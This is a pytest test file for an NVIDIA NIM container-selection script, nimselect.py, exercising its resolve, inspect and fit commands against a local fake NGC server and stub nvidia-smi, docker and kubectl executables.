# SPDX-FileCopyrightText: Copyright (c) 2026 NVIDIA CORPORATION & AFFILIATES. All rights reserved.
# SPDX-License-Identifier: Apache-2.0

"""Tests for scripts/nimselect.py: resolve, inspect and fit end to end, as subprocesses.

NGC answers come from a local HTTP server (TEST_NGC_BASE of ns_testkit.run_cli); nvidia-smi,
docker and kubectl are small fake executables written to tmp_path and found on PATH.
"""

from __future__ import annotations

import json
import os
import shutil
import subprocess
import sys
from collections.abc import Iterable
from pathlib import Path
from typing import Any

import choose
import ngc_api
import nimselect
import ns_common as ns
import pytest
from ns_testkit import (
    CLOSE,
    SCRIPTS,
    FakeNgc,
    fake_docker,
    fixture,
    fixture_json,
    run_cli,
    serve,
    set_ngc_base,
)

LLAMA_ID = "nim/meta/llama-3.1-8b-instruct"
REPO_PATH = f"/v2/repos/{LLAMA_ID}"
SEARCH_PATH = "/v2/search/catalog/resources/CONTAINER"
METADATA_PATH = "/v2/nim/metadata"
H100_PCI = "2321:10de"


def ngc_env(server: FakeNgc, **extra: str) -> dict[str, str]:
    return {"TEST_NGC_BASE": server.base, "NIM_SELECT_RETRY_DELAY": "0", **extra}


def repo_routes() -> dict[str, Any]:
    return {REPO_PATH: (200, fixture_json("ngc", "repo-llama-3.1-8b-instruct.json"))}


def h100_env(**changes: Any) -> dict[str, Any]:
    """An Environment object for the 8x H100 NVL host the fixtures came from."""
    group = {
        "name": "NVIDIA H100 NVL",
        "pci_device_id": H100_PCI,
        "pci_device_ids": [H100_PCI],
        "pci_source": "nvidia-smi",
        "memory_mib": 95830,
        "memory_gb": 100.48,
        "unified_memory": False,
        "compute_capability": "9.0",
        "count": 8,
        "idle": 8,
        "indices": list(range(8)),
        "idle_indices": list(range(8)),
        "node_count": 1,
        "driver_version": "580.126.09",
    }
    env: dict[str, Any] = {
        "schema": "nim-select/environment/v1",
        "target": "host",
        "captured_at": "2026-10-23T00:00:00Z",
        "context": None,
        "namespace": None,
        "groups": [group],
        "gpus_known": True,
        "driver_version": "580.126.09",
        "cpu_count": 256,
        "memory_gb": 2434.7,
        "arch": "amd64",
        "disk_free_gb": 500.0,
        "gpu_quota": None,
        "docker": {"present": True, "nvidia_runtime": True, "cdi": True},
        "conditions": [],
    }
    env.update(changes)
    return env


def write_env(tmp_path: Path, env: dict[str, Any]) -> Path:
    path = tmp_path / "env.json"
    path.write_text(json.dumps(env), encoding="utf-8")
    return path


def fake_tool(tmp_path: Path, name: str, body: str) -> Path:
    """A /bin/sh executable that stands in for nvidia-smi, docker or kubectl."""
    path = tmp_path / name
    path.write_text("#!/bin/sh\n" + body, encoding="utf-8")
    path.chmod(0o755)
    return path


def on_path(folder: Path) -> str:
    """A PATH that finds the fake tools in `folder` first (they need /bin for `cat`)."""
    return str(folder) + os.pathsep + os.defpath


def host_tools(tmp_path: Path, smi_csv: str = "nvidia-smi-h100nvl-8.csv") -> dict[str, str]:
    """Fake nvidia-smi and docker on PATH, and the TEST_MEMINFO hook (run_cli's runner only)."""
    fake_tool(tmp_path, "nvidia-smi", f"cat '{fixture('env', smi_csv)}'\n")
    fake_tool(tmp_path, "docker", fake_docker(fixture("env", "docker-info-h100nvl.json")) + "\n")
    return {"PATH": on_path(tmp_path), "TEST_MEMINFO": str(fixture("env", "meminfo-h100nvl.txt"))}


# `kubectl config get-contexts -o name` of the fake kubectl: `default` (k3s's one) and `c`
KUBE_CONTEXTS = "  *get-contexts*) printf 'default\\nc\\n' ;;\n"


def kube_tools(tmp_path: Path, nodes: Path | None = None) -> dict[str, str]:
    """A fake kubectl on PATH whose `get nodes` prints `nodes` (default: the k3s fixture)."""
    nodes = nodes or fixture("env", "kubectl-nodes-h100nvl.json")
    quota = '{"apiVersion": "v1", "kind": "List", "items": []}'
    fake_tool(
        tmp_path,
        "kubectl",
        f"case \"$*\" in\n{KUBE_CONTEXTS}  *resourcequota*) echo '{quota}' ;;\n"
        f"  *nodes*) cat '{nodes}' ;;\n"
        '  *) echo "unexpected kubectl call: $*" >&2; exit 1 ;;\nesac\n',
    )
    return {"PATH": on_path(tmp_path)}


# --- help -----------------------------------------------------------------------------------


@pytest.mark.parametrize("command", [[], ["locate"], ["resolve"], ["inspect"], ["fit"], ["select"]])
def test_every_command_has_help_with_an_example(command: list[str]) -> None:
    proc = subprocess.run(
        [sys.executable, str(SCRIPTS / "nimselect.py"), *command, "--help"],
        capture_output=True,
        text=True,
        stdin=subprocess.DEVNULL,
        timeout=60,
        check=False,
    )
    assert proc.returncode == 0, proc.stderr
    # run as SKILL.md runs it: isolated, by its full path, with files under ~/.cache/nim-select
    assert 'Example: python3 -I "<SKILL_DIR>/scripts/nimselect.py"' in proc.stdout


def test_usage_errors_are_json() -> None:
    code, payload = run_cli("nimselect.py", "fit", "meta/llama-3.1-8b-instruct")
    assert code == 2
    assert payload["errors"][0]["code"] == "bad_input"
    assert "--env" in payload["errors"][0]["message"]


# --- resolve --------------------------------------------------------------------------------


def test_resolve_image_ref_picks_newest_version_tag(tmp_path: Path) -> None:
    out = tmp_path / "resolved.json"
    with serve(repo_routes()) as server:
        code, payload = run_cli(
            "nimselect.py",
            "resolve",
            "nvcr.io/nim/meta/llama-3.1-8b-instruct",
            "--out",
            str(out),
            env=ngc_env(server),
        )
    assert code == 0, payload
    assert (payload["ok"], payload["state"], payload["next"]) == (True, "resolved", "run_inspect")
    facts = payload["facts"]
    assert facts["resource_id"] == LLAMA_ID
    assert facts["model"] == "meta/llama-3.1-8b-instruct"
    assert facts["tag"] == "2.1.4"
    assert facts["image"] == "nvcr.io/nim/meta/llama-3.1-8b-instruct:2.1.4"
    assert facts["latest_tag_field"] == "latest"
    assert len(facts["tags"]) == 15
    assert facts["architectures"] == ["amd64", "arm64"]
    assert facts["image_size_gb"] == 13.82
    assert facts["nvaie_supported"] is True
    assert facts["can_guest_pull"] is True
    assert facts["mapping"] == "exact"
    assert json.loads(out.read_text(encoding="utf-8")) == facts


def test_resolve_older_tag_drops_latest_only_facts() -> None:
    with serve(repo_routes()) as server:
        code, payload = run_cli(
            "nimselect.py", "resolve", f"{LLAMA_ID}", "--tag", "1.15.5", env=ngc_env(server)
        )
    assert code == 0, payload
    assert payload["facts"]["tag"] == "1.15.5"
    assert payload["facts"]["tag_source"] == "requested"
    assert payload["facts"]["architectures"] is None
    assert payload["facts"]["image_size_gb"] is None


DISTILL_ID = "nim/deepseek-ai/deepseek-r1-distill-llama-8b"
# Its NGC record on 2026-11-04: latestTag is an RTX build, not the newest version 1.5.2.
DISTILL_REPO = {
    "name": "deepseek-r1-distill-llama-8b",
    "tags": ["1.8.0-RTX", "1.5.2", "1", "latest", "1.5"],
    "latestTag": "1.8.0-RTX",
    "latestArchitectureVariants": [{"os": "linux", "architecture": "amd64"}],
    "latestImageSize": 9785475578,
}


def test_resolve_takes_no_latest_facts_from_another_build() -> None:
    """NGC's latest* fields describe the image tagged latestTag. When that is another build than
    the newest version, the newest image's architectures and size are not recorded."""
    with serve({f"/v2/repos/{DISTILL_ID}": (200, DISTILL_REPO)}) as server:
        code, payload = run_cli("nimselect.py", "resolve", DISTILL_ID, env=ngc_env(server))
        assert code == 0, payload
        facts = payload["facts"]
        assert (facts["tag"], facts["latest_tag_field"]) == ("1.5.2", "1.8.0-RTX")
        assert (facts["architectures"], facts["image_size_gb"]) == (None, None)
        code, payload = run_cli(
            "nimselect.py", "resolve", DISTILL_ID, "--tag", "1.8.0-RTX", env=ngc_env(server)
        )
    assert code == 0, payload
    facts = payload["facts"]
    assert (facts["architectures"], facts["image_size_gb"]) == (["amd64"], 9.79)


# A hotfix pushed to an older line after the newest version: latestTag 1.15.6 is newer than 2.1.4
# by date, and NGC's latest* fields describe that arm64 hotfix image only.
HOTFIX_REPO = {
    "name": "llama-3.1-8b-instruct",
    "tags": ["2.1.4", "2.0.13", "1.15.6", "1.15.5", "latest"],
    "latestTag": "1.15.6",
    "latestArchitectureVariants": [{"os": "linux", "architecture": "arm64"}],
    "latestImageSize": 8_123_456_789,
}


def test_a_hotfix_on_an_older_line_lends_the_newest_no_latest_facts() -> None:
    """The newest version 2.1.4 gets neither the CPU architectures nor the size of latestTag
    1.15.6, an older line's hotfix pushed later: whether the image list is public or not, and
    whether it lists 2.1.4 or not. 1.15.6 itself keeps them."""
    hidden = nimselect.ImageList(LLAMA_ID, {}, NOT_PUBLIC)
    for listed in (hidden, nimselect.ImageList(LLAMA_ID, {})):
        assert nimselect.image_facts(HOTFIX_REPO, "2.1.4", listed) == (None, None, None)
        assert nimselect.image_facts(HOTFIX_REPO, "1.15.6", listed) == (["arm64"], 8123456789, None)
    own = nimselect.ImageList(LLAMA_ID, {"2.1.4": ngc_api.Image("sha256:a", ("amd64",), 13)})
    assert nimselect.image_facts(HOTFIX_REPO, "2.1.4", own) == (["amd64"], 13, None)
    routes = {REPO_PATH: (200, HOTFIX_REPO), f"{REPO_PATH}/images": FORBIDDEN}
    with serve(routes) as server:
        code, payload = run_cli("nimselect.py", "resolve", LLAMA_ID, env=ngc_env(server))
        assert code == 0, payload
        facts = payload["facts"]
        assert (facts["tag"], facts["latest_tag_field"]) == ("2.1.4", "1.15.6")
        assert (facts["architectures"], facts["image_size_gb"]) == (None, None)
        assert not any("taken to be the same image" in note for note in facts["notes"])
        code, payload = run_cli(
            "nimselect.py", "resolve", LLAMA_ID, "--tag", "1.15.6", env=ngc_env(server)
        )
    assert code == 0, payload
    assert (payload["facts"]["architectures"], payload["facts"]["image_size_gb"]) == (
        ["arm64"],
        8.12,
    )


NOT_PUBLIC = "NGC answered HTTP 403 for the images of nim/x/y (requestId r)"


@pytest.mark.parametrize(
    ("latest", "tag", "recorded", "assumed"),
    [
        ("1", "1.7.0-variant", True, True),
        ("1.7-variant", "1.7.0-variant", True, True),
        ("latest", "1.7.0-variant", True, True),
        ("1.6.0-variant", "1.6.0-variant", True, False),
        ("1.8.0-RTX", "1.7.0-variant", False, False),
        ("1", "1.6.0-variant", False, False),
        (None, "1.7.0-variant", False, False),
    ],
)
def test_the_record_is_used_only_without_the_image_list(
    latest: str | None, tag: str, recorded: bool, assumed: bool
) -> None:
    """The record is latestTag's image. Without a public image list it is also used for the
    newest tag when latestTag is `latest` or an alias of it (nim/qwen/qwen3.5-35b-a3b: latestTag
    `1`, newest `1.7.0-variant`), with a note, never for another build or an older tag. With the
    list, each tag's own entry is used."""
    repo = {
        "tags": ["latest", "1.8.0-RTX", "1.7.0-variant", "1.7", "1", "1.6.0-variant"],
        "latestTag": latest,
        "latestArchitectureVariants": [
            {"os": "linux", "architecture": "arm64"},
            {"os": "linux", "architecture": "amd64"},
            {"os": "unknown", "architecture": "unknown"},
        ],
        "latestImageSize": 9599378789,
    }
    hidden = nimselect.ImageList("nim/x/y", {}, NOT_PUBLIC)
    archs, size, note = nimselect.image_facts(repo, tag, hidden)
    assert archs == (["amd64", "arm64"] if recorded else None)
    assert size == (9599378789 if recorded else None)
    assert (note is not None) is assumed
    if assumed:
        assert NOT_PUBLIC in note and "taken to be the same image" in note
    # a public list: the tag's own entry, or nothing but the record of latestTag itself
    own = ngc_api.Image("sha256:own", ("amd64",), 14887375363)
    public = nimselect.ImageList("nim/x/y", {tag: own})
    assert nimselect.image_facts(repo, tag, public) == (["amd64"], 14887375363, None)
    empty = nimselect.ImageList("nim/x/y", {})
    expected = (["amd64", "arm64"], 9599378789, None) if tag == latest else (None, None, None)
    assert nimselect.image_facts(repo, tag, empty) == expected


GPT_OSS_ID = "nim/openai/gpt-oss-20b"
# Its record on 2026-11-04: `latest` is 2.1.6, which the record's tags do not list yet.
GPT_OSS_REPO = {
    "name": "gpt-oss-20b",
    "tags": ["2.1.5", "2.1.4", "2.0.13", "latest", "1.12", "1"],
    "latestTag": "latest",
    "latestArchitectureVariants": [
        {"os": "linux", "architecture": "arm64"},
        {"os": "linux", "architecture": "amd64"},
    ],
    "latestImageSize": 11975569582,
}


def gpt_oss_images(arch_2_1_5: list[str]) -> tuple[int, dict[str, Any]]:
    """GET /repos/nim/openai/gpt-oss-20b/images: `latest` is 2.1.6, another image than 2.1.5."""

    def image(tag: str, digest: str, size: int, archs: list[str]) -> dict[str, Any]:
        variants = [{"os": "linux", "architecture": a} for a in archs]
        return {"tag": tag, "digest": digest, "size": size, "architectureVariants": variants}

    return 200, {
        "images": [
            image("latest", "sha256:741f74f7c810", 11975569582, BOTH),
            image("2.1.6", "sha256:741f74f7c810", 11975569582, BOTH),
            image("2.1.5", "sha256:5c77e2409b41", 14887375363, arch_2_1_5),
            image("2.1.4", "sha256:2cdad79674fc", 13819791260, BOTH),
        ]
    }


def test_resolve_takes_the_tags_own_image_from_the_list() -> None:
    """latestTag is `latest`, but `latest` is 2.1.6 and the newest listed tag is 2.1.5: its own
    entry gives 14.89 GB, not the record's 11.98 GB."""
    routes = {
        f"/v2/repos/{GPT_OSS_ID}": (200, GPT_OSS_REPO),
        f"/v2/repos/{GPT_OSS_ID}/images": gpt_oss_images(BOTH),
    }
    with serve(routes) as server:
        code, payload = run_cli("nimselect.py", "resolve", GPT_OSS_ID, env=ngc_env(server))
    assert code == 0, payload
    facts = payload["facts"]
    assert (facts["tag"], facts["latest_tag_field"]) == ("2.1.5", "latest")
    assert (facts["architectures"], facts["image_size_gb"]) == (BOTH, 14.89)
    assert not any("taken to be the same image" in note for note in facts["notes"])


UNAVAILABLE = (503, {"requestStatus": {"statusCode": "UNAVAILABLE", "requestId": "req-503"}})


@pytest.mark.parametrize(
    ("answer", "problem"),
    [
        (CLOSE, "Remote end closed connection without response"),
        ((200, {}), "without an images list"),
        (UNAVAILABLE, "HTTP 503"),
    ],
    ids=["connection-closed", "not-an-image-list", "503-after-retries"],
)
def test_an_image_list_that_cannot_be_read_is_left_out(answer: Any, problem: str) -> None:
    """The image list is optional: when it cannot be read even though the repository just was,
    resolve goes on with the repository record and says why, as for a 403."""
    routes = {**repo_routes(), f"{REPO_PATH}/images": answer}
    with serve(routes) as server:
        code, payload = run_cli("nimselect.py", "resolve", LLAMA_ID, env=ngc_env(server))
        requested = list(server.requests)
    assert code == 0, payload
    facts = payload["facts"]
    assert (facts["tag"], facts["architectures"], facts["image_size_gb"]) == ("2.1.4", BOTH, 13.82)
    [note] = [n for n in facts["notes"] if problem in n]
    assert "come from the repository record of the image tagged latest" in note
    attempts = 1 if answer[0] == 200 else 3
    assert requested.count(f"{REPO_PATH}/images") == attempts


def test_a_503_on_the_image_list_is_retried_and_its_digests_used() -> None:
    """The image list answers 503, then 200: its digests say `1.8` is still the 1.8.1 image, so
    1.8.1 stays the newest (by its version numbers alone, `1.8` would be 1.8.3-variant)."""
    rid = "nim/nvidia/nemotron-3-super-120b-a12b-experimental"
    tags = ["1.8.3-variant", "1.8", "1.8.1", "latest"]
    repo = {"name": rid.rsplit("/", 1)[-1], "tags": tags, "latestTag": "latest"}
    images = same_image(["1.8", "1.8.1"], "sha256:a7e96e45d2ad")[1]["images"]
    images += same_image(["1.8.3-variant", "latest"], "sha256:e8355971fc7e")[1]["images"]
    listed = [UNAVAILABLE, (200, {"images": images})]
    routes = {f"/v2/repos/{rid}": (200, repo), f"/v2/repos/{rid}/images": listed}
    with serve(routes) as server:
        code, payload = run_cli("nimselect.py", "resolve", rid, env=ngc_env(server))
        requested = list(server.requests)
    assert code == 0, payload
    assert (payload["facts"]["tag"], payload["facts"]["architectures"]) == ("1.8.1", BOTH)
    assert requested.count(f"/v2/repos/{rid}/images") == 2


def test_a_size_that_is_not_a_finite_number_is_not_recorded() -> None:
    """latestImageSize NaN, which Python's JSON parser accepts: no size, and still one JSON
    object rather than a traceback."""
    repo = fixture_json("ngc", "repo-llama-3.1-8b-instruct.json")
    routes = {REPO_PATH: (200, {**repo, "latestImageSize": float("nan")})}
    routes[f"{REPO_PATH}/images"] = FORBIDDEN
    with serve(routes) as server:
        code, payload = run_cli("nimselect.py", "resolve", LLAMA_ID, env=ngc_env(server))
    assert code == 0, payload
    assert (payload["facts"]["architectures"], payload["facts"]["image_size_gb"]) == (BOTH, None)
    hidden = nimselect.ImageList(LLAMA_ID, {}, NOT_PUBLIC)
    for size in (float("inf"), "13819792120", True):
        record = {"latestTag": "latest", "latestImageSize": size}
        assert nimselect.image_facts(record, "latest", hidden) == (None, None, None)


def test_select_checks_the_tags_own_architectures_not_the_record_of_latest(
    tmp_path: Path,
) -> None:
    """arm64 host; the record of `latest` lists arm64, but 2.1.5 is amd64 only."""
    routes = {
        f"/v2/repos/{GPT_OSS_ID}": (200, GPT_OSS_REPO),
        f"/v2/repos/{GPT_OSS_ID}/images": gpt_oss_images(["amd64"]),
        SEARCH_PATH: (200, search_body(GPT_OSS_ID)),
        meta_key(GPT_OSS_ID, "2.1.5"): FITS,
    }
    code, payload, requested = run_select(
        tmp_path, routes, GPT_OSS_ID, "--max-images", "1", env=h100_env(arch="arm64")
    )
    assert code == 0, payload
    assert considered(payload) == [("2.1.5", "newest", "published", "does_not_fit")]
    assert payload["facts"]["rejected"]["counts"] == {"cpu_arch_unsupported": 1}
    assert f"/v2/repos/{GPT_OSS_ID}/images" in requested


def test_resolve_latest_is_replaced_by_a_version() -> None:
    with serve(repo_routes()) as server:
        code, payload = run_cli(
            "nimselect.py", "resolve", "meta/llama-3.1-8b-instruct:latest", env=ngc_env(server)
        )
    assert code == 0, payload
    assert payload["facts"]["tag"] == "2.1.4"
    assert payload["facts"]["notes"]


def test_resolve_bare_repo_name_searches_and_takes_the_exact_name() -> None:
    routes = {SEARCH_PATH: (200, fixture_json("ngc", "search-llama.json")), **repo_routes()}
    with serve(routes) as server:
        code, payload = run_cli(
            "nimselect.py", "resolve", "llama-3.1-8b-instruct", env=ngc_env(server)
        )
        requested = list(server.requests)
    assert code == 0, payload
    assert payload["facts"]["resource_id"] == LLAMA_ID
    assert any(path.startswith(SEARCH_PATH) for path in requested)


def test_resolve_free_text_with_many_matches_asks_the_user() -> None:
    routes = {SEARCH_PATH: (200, fixture_json("ngc", "search-llama.json"))}
    with serve(routes) as server:
        code, payload = run_cli("nimselect.py", "resolve", "llama", env=ngc_env(server))
    assert code == 3
    assert (payload["ok"], payload["state"], payload["next"]) == (False, "resolve", "ask_user")
    assert payload["errors"][0]["code"] == "model_ambiguous"
    candidates = payload["facts"]["candidates"]
    assert 1 < len(candidates) <= 10
    assert LLAMA_ID in {c["resource_id"] for c in candidates}


def llama4_search() -> dict[str, Any]:
    """A search answer as NGC gives it for "llama 4 scout": any word matches, so Llama 4 Scout comes
    with Llama 4 Maverick and other NIMs that have a 4 in their names."""

    def resource(rid: str, display: str) -> dict[str, Any]:
        return {"resourceId": rid, "name": rid.rsplit("/", 1)[-1], "displayName": display}

    found = [
        resource("nim/meta/llama-4-scout-17b-16e-instruct", "Llama 4 Scout 17B 16E Instruct"),
        resource("nim/meta/llama-4-maverick-17b-128e-instruct", "Llama 4 Maverick 17B 128E Instruct"),
        resource("nim/nvidia/nemotron-4-340b-instruct", "nemotron-4-340b-instruct"),
        resource("nim/microsoft/phi-4-mini-instruct", "phi-4-mini-instruct"),
    ]
    group = {"groupValue": "CONTAINER", "resources": found}
    return {"resultTotal": 4, "resultPageTotal": 1, "results": [group]}


SCOUT_ID = "nim/meta/llama-4-scout-17b-16e-instruct"


@pytest.mark.parametrize(
    ("query", "note"),
    [
        # only one result has every word: picked, and a note says so
        ("Llama 4 Scout", True),
        ("scout", True),
        # the catalog's display name is an exact match: no note needed
        ("Llama 4 Scout 17B 16E Instruct", False),
    ],
)
def test_resolve_takes_the_one_search_result_with_every_word(query: str, note: bool) -> None:
    repo = fixture_json("ngc", "repo-llama-3.1-8b-instruct.json")
    repo["name"] = SCOUT_ID.rsplit("/", 1)[-1]
    routes = {SEARCH_PATH: (200, llama4_search()), f"/v2/repos/{SCOUT_ID}": (200, repo)}
    with serve(routes) as server:
        code, payload = run_cli("nimselect.py", "resolve", query, env=ngc_env(server))
    assert code == 0, payload
    assert payload["facts"]["resource_id"] == SCOUT_ID
    noted = [n for n in payload["facts"]["notes"] if "has every word of it" in n]
    assert bool(noted) is note
    if note:
        assert f"only {SCOUT_ID} has every word" in noted[0] and "returned 4 NIMs" in noted[0]


def test_resolve_shows_the_results_with_every_word_first_when_several_have_them() -> None:
    with serve({SEARCH_PATH: (200, llama4_search())}) as server:
        code, payload = run_cli("nimselect.py", "resolve", "llama 4", env=ngc_env(server))
    assert code == 3, payload
    error = payload["errors"][0]
    assert error["code"] == "model_ambiguous" and error["message"].startswith("2 NIMs match")
    assert [c["resource_id"] for c in payload["facts"]["candidates"]] == [
        SCOUT_ID,
        "nim/meta/llama-4-maverick-17b-128e-instruct",
    ]


def test_resolve_ambiguous_name_with_a_tag_picks_the_one_nim_that_has_it() -> None:
    search = fixture_json("ngc", "search-llama.json")
    with_tag = fixture_json("ngc", "repo-llama-3.1-8b-instruct.json")
    without = {**with_tag, "tags": ["1.0.0"], "latestTag": "1.0.0"}
    routes: dict[str, Any] = {SEARCH_PATH: (200, search), **repo_routes()}
    for group in search["results"]:
        for resource in group["resources"]:
            if resource["resourceId"] != LLAMA_ID:
                routes[f"/v2/repos/{resource['resourceId']}"] = (200, without)
    with serve(routes) as server:
        code, payload = run_cli(
            "nimselect.py", "resolve", "llama", "--tag", "2.1.4", env=ngc_env(server)
        )
    assert code == 0, payload
    assert (payload["facts"]["resource_id"], payload["facts"]["tag"]) == (LLAMA_ID, "2.1.4")
    notes = payload["facts"]["notes"]
    assert any(f"only {LLAMA_ID} has tag 2.1.4" in note for note in notes)


def test_resolve_ambiguous_name_with_a_tag_several_have_still_asks() -> None:
    search = fixture_json("ngc", "search-llama.json")
    repo = fixture_json("ngc", "repo-llama-3.1-8b-instruct.json")
    routes: dict[str, Any] = {SEARCH_PATH: (200, search)}
    for group in search["results"]:
        for resource in group["resources"]:
            routes[f"/v2/repos/{resource['resourceId']}"] = (200, repo)
    with serve(routes) as server:
        code, payload = run_cli(
            "nimselect.py", "resolve", "llama", "--tag", "2.1.4", env=ngc_env(server)
        )
    assert code == 3
    assert payload["errors"][0]["code"] == "model_ambiguous"


def test_resolve_unknown_repo_is_not_found() -> None:
    with serve({}) as server:
        code, payload = run_cli(
            "nimselect.py", "resolve", "nim/meta/does-not-exist-xyz", env=ngc_env(server)
        )
    assert code == 3
    assert payload["next"] == "ask_user"
    assert payload["errors"][0]["code"] == "model_not_found"


def test_resolve_search_without_results_is_not_found() -> None:
    empty = {"resultTotal": 0, "resultPageTotal": 0, "results": []}
    with serve({SEARCH_PATH: (200, empty)}) as server:
        code, payload = run_cli("nimselect.py", "resolve", "no such model", env=ngc_env(server))
    assert code == 3
    assert payload["errors"][0]["code"] == "model_not_found"


def test_resolve_missing_tag_lists_tags() -> None:
    with serve(repo_routes()) as server:
        code, payload = run_cli(
            "nimselect.py", "resolve", LLAMA_ID, "--tag", "9.9.9", env=ngc_env(server)
        )
    assert code == 3
    assert payload["next"] == "ask_user"
    assert payload["errors"][0]["code"] == "tag_not_found"


def test_resolve_two_different_tags_is_bad_input() -> None:
    code, payload = run_cli(
        "nimselect.py", "resolve", f"nvcr.io/{LLAMA_ID}:2.1.4", "--tag", "1.15.5"
    )
    assert code == 2
    assert payload["errors"][0]["code"] == "tag_conflict"


def test_resolve_mirror_maps_by_name_with_a_warning() -> None:
    with serve(repo_routes()) as server:
        code, payload = run_cli(
            "nimselect.py",
            "resolve",
            "registry.example.com/nim/meta/llama-3.1-8b-instruct:2.1.4",
            env=ngc_env(server),
        )
    assert code == 0, payload
    facts = payload["facts"]
    assert (facts["resource_id"], facts["tag"], facts["mapping"]) == (LLAMA_ID, "2.1.4", "by_name")
    assert facts["source_registry"] == "registry.example.com"
    assert any("same name and tag" in w for w in facts["warnings"])


def test_resolve_unreachable_ngc_is_an_external_failure() -> None:
    with serve({}) as server:
        dead = ngc_env(server)
    code, payload = run_cli("nimselect.py", "resolve", LLAMA_ID, env=dead)
    assert code == 4
    assert payload["next"] == "fix_errors"
    assert payload["errors"][0]["code"] == "ngc_unreachable"


# --- inspect --------------------------------------------------------------------------------


def test_inspect_host_with_fake_tools(tmp_path: Path) -> None:
    out = tmp_path / "env.json"
    code, payload = run_cli(
        "nimselect.py",
        "inspect",
        "--cache-dir",
        str(tmp_path),
        "--out",
        str(out),
        env=host_tools(tmp_path),
    )
    assert code == 0, payload
    assert (payload["state"], payload["next"]) == ("inspected", "run_fit")
    env = payload["facts"]
    assert env["schema"] == "nim-select/environment/v1"
    assert env["target"] == "host"
    assert env["gpus_known"] is True
    [group] = env["groups"]
    assert (group["pci_device_id"], group["count"], group["idle"]) == (H100_PCI, 8, 8)
    # decimal GB cut (not rounded) to 2 decimals so VRAM is never overstated: 100.485 -> 100.48
    assert group["memory_gb"] == 100.48
    assert env["driver_version"] == "580.126.09"
    assert env["memory_gb"] == 2434.69  # the TEST_MEMINFO file, not this machine's /proc/meminfo
    assert env["docker"] == {"present": True, "nvidia_runtime": True, "cdi": False}
    assert json.loads(out.read_text(encoding="utf-8")) == env


def test_inspect_host_gpu_subset(tmp_path: Path) -> None:
    code, payload = run_cli(
        "nimselect.py",
        "inspect",
        "--gpus",
        "0,1",
        "--cache-dir",
        str(tmp_path),
        env=host_tools(tmp_path),
    )
    assert code == 0, payload
    assert payload["facts"]["groups"][0]["count"] == 2


def test_inspect_mig_host_asks_the_user(tmp_path: Path) -> None:
    rows = fixture("env", "nvidia-smi-h100nvl-8.csv").read_text(encoding="utf-8")
    mig = tmp_path / "mig.csv"
    mig.write_text(rows.replace("Disabled", "Enabled"), encoding="utf-8")
    tools = host_tools(tmp_path)
    fake_tool(tmp_path, "nvidia-smi", f"cat '{mig}'\n")
    code, payload = run_cli("nimselect.py", "inspect", "--cache-dir", str(tmp_path), env=tools)
    assert code == 0, payload
    assert payload["facts"]["gpus_known"] is False
    assert payload["next"] == "ask_user"


def test_inspect_rejects_bad_gpu_list(tmp_path: Path) -> None:
    code, payload = run_cli("nimselect.py", "inspect", "--gpus", "first", env=host_tools(tmp_path))
    assert code == 2
    assert payload["errors"][0]["code"] == "bad_gpus"


def test_inspect_host_rejects_kube_flags(tmp_path: Path) -> None:
    code, payload = run_cli("nimselect.py", "inspect", "--context", "a", env=host_tools(tmp_path))
    assert code == 2
    assert payload["errors"][0]["code"] == "bad_input"


def test_inspect_without_nvidia_smi_is_a_precondition(tmp_path: Path) -> None:
    tools = host_tools(tmp_path)
    (tmp_path / "nvidia-smi").unlink()
    tools["PATH"] = str(tmp_path)  # docker is there, nvidia-smi is not
    code, payload = run_cli("nimselect.py", "inspect", "--cache-dir", str(tmp_path), env=tools)
    assert code == 3
    assert payload["errors"][0]["code"] == "nvidia_smi_missing"


def test_inspect_k8s_with_fake_kubectl(tmp_path: Path) -> None:
    code, payload = run_cli(
        "nimselect.py",
        "inspect",
        "--target",
        "k8s",
        "--context",
        "default",
        "--namespace",
        "nim",
        env=kube_tools(tmp_path),
    )
    assert code == 0, payload
    env = payload["facts"]
    assert (env["target"], env["context"], env["namespace"]) == ("k8s", "default", "nim")
    assert env["gpus_known"] is True
    [group] = env["groups"]
    assert group["count"] == 8
    assert H100_PCI in group["pci_device_ids"]
    assert group["pci_source"] == "product-table"


def test_inspect_k8s_with_a_context_the_kubeconfig_lacks_asks_the_user(tmp_path: Path) -> None:
    """The user named prod-gpu, but the kubeconfig has only default and c: inspect asks no
    cluster, never falls back to the current context, and names the contexts it has."""
    out = tmp_path / "env.json"
    code, payload = run_cli(
        "nimselect.py",
        "inspect",
        "--target",
        "k8s",
        "--context",
        "prod-gpu",
        "--namespace",
        "nim",
        "--out",
        str(out),
        env=kube_tools(tmp_path),
    )
    assert (code, payload["ok"], payload["state"], payload["next"]) == (
        3,
        False,
        "inspect",
        "ask_user",
    )
    [error] = payload["errors"]
    assert error["code"] == "context_not_found" and "never pick one" in error["fix"]
    assert payload["facts"] == {"contexts": ["default", "c"]}
    assert not out.exists()


@pytest.mark.parametrize(
    "flags", [["--context", "default"], ["--namespace", "nim"], []], ids=["no-ns", "no-ctx", "none"]
)
def test_inspect_k8s_needs_context_and_namespace(tmp_path: Path, flags: list[str]) -> None:
    code, payload = run_cli(
        "nimselect.py", "inspect", "--target", "k8s", *flags, env=kube_tools(tmp_path)
    )
    assert code == 2
    assert payload["next"] == "ask_user"
    assert payload["errors"][0]["code"] == "context_required"


def test_inspect_k8s_checks_a_named_context_before_asking_for_the_namespace(
    tmp_path: Path,
) -> None:
    """Only a context is named, and the kubeconfig lacks it: inspect says so with the contexts it
    has, so the agent asks for the context and the namespace in one question, not one after the
    other."""
    code, payload = run_cli(
        "nimselect.py",
        "inspect",
        "--target",
        "k8s",
        "--context",
        "prod-gpu",
        env=kube_tools(tmp_path),
    )
    assert (code, payload["next"]) == (3, "ask_user")
    assert payload["errors"][0]["code"] == "context_not_found"
    assert payload["facts"] == {"contexts": ["default", "c"]}


# --- fit ------------------------------------------------------------------------------------


def metadata_file(name: str = "metadata-llama-3.1-8b-instruct-2.1.4.json") -> str:
    return str(fixture("ngc", name))


def assert_fits_with_handoff(payload: dict[str, Any]) -> dict[str, Any]:
    assert (payload["ok"], payload["state"], payload["next"]) == (
        True,
        "fits",
        "confirm_with_user",
    )
    facts = payload["facts"]
    recommended = facts["recommended"]
    assert recommended["verdict"] == "fits"
    assert recommended["precision"] == "fp8"
    assert recommended["tier"] == "tested"
    assert recommended["gpus_required"] == 1
    assert facts["handoff"] == {
        "model": "meta/llama-3.1-8b-instruct",
        "image": "nvcr.io/nim/meta/llama-3.1-8b-instruct:2.1.4",
        "model_profile": recommended["profile_id"],
        "verdict": "fits",
        "backend": "vllm",
        "gpus": "device=0",
        "gpu_ids": [0],
        "gpu_count": 1,
        "gpu_name": "NVIDIA H100 NVL",
        "confirm_with": "list-model-profiles",
    }
